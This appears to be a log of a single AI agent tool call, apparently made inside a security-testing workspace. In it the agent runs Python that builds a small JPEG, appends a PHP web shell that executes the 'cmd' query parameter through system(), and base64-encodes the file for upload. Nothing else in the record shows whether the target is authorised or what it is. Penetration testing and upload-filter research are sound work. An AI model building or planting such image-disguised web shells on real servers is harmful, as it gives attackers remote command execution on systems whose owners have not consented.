# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 \u003c\u003c 'EOF'\nfrom PIL import Image\nimport io, base64\nb=io.BytesIO(); Image.new('RGB',(10,10),(255,0,0)).save(b,'JPEG')\nd=b.getvalue()+b'\\n\u003c?php system($_GET[\"cmd\"]); ?\u003e\\n'\nopen('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/shell2_b64.txt','w').write(base64.b64encode(d).decode())\nprint('ok')\nEOF"},"identifier":"b64_shell2"}
```

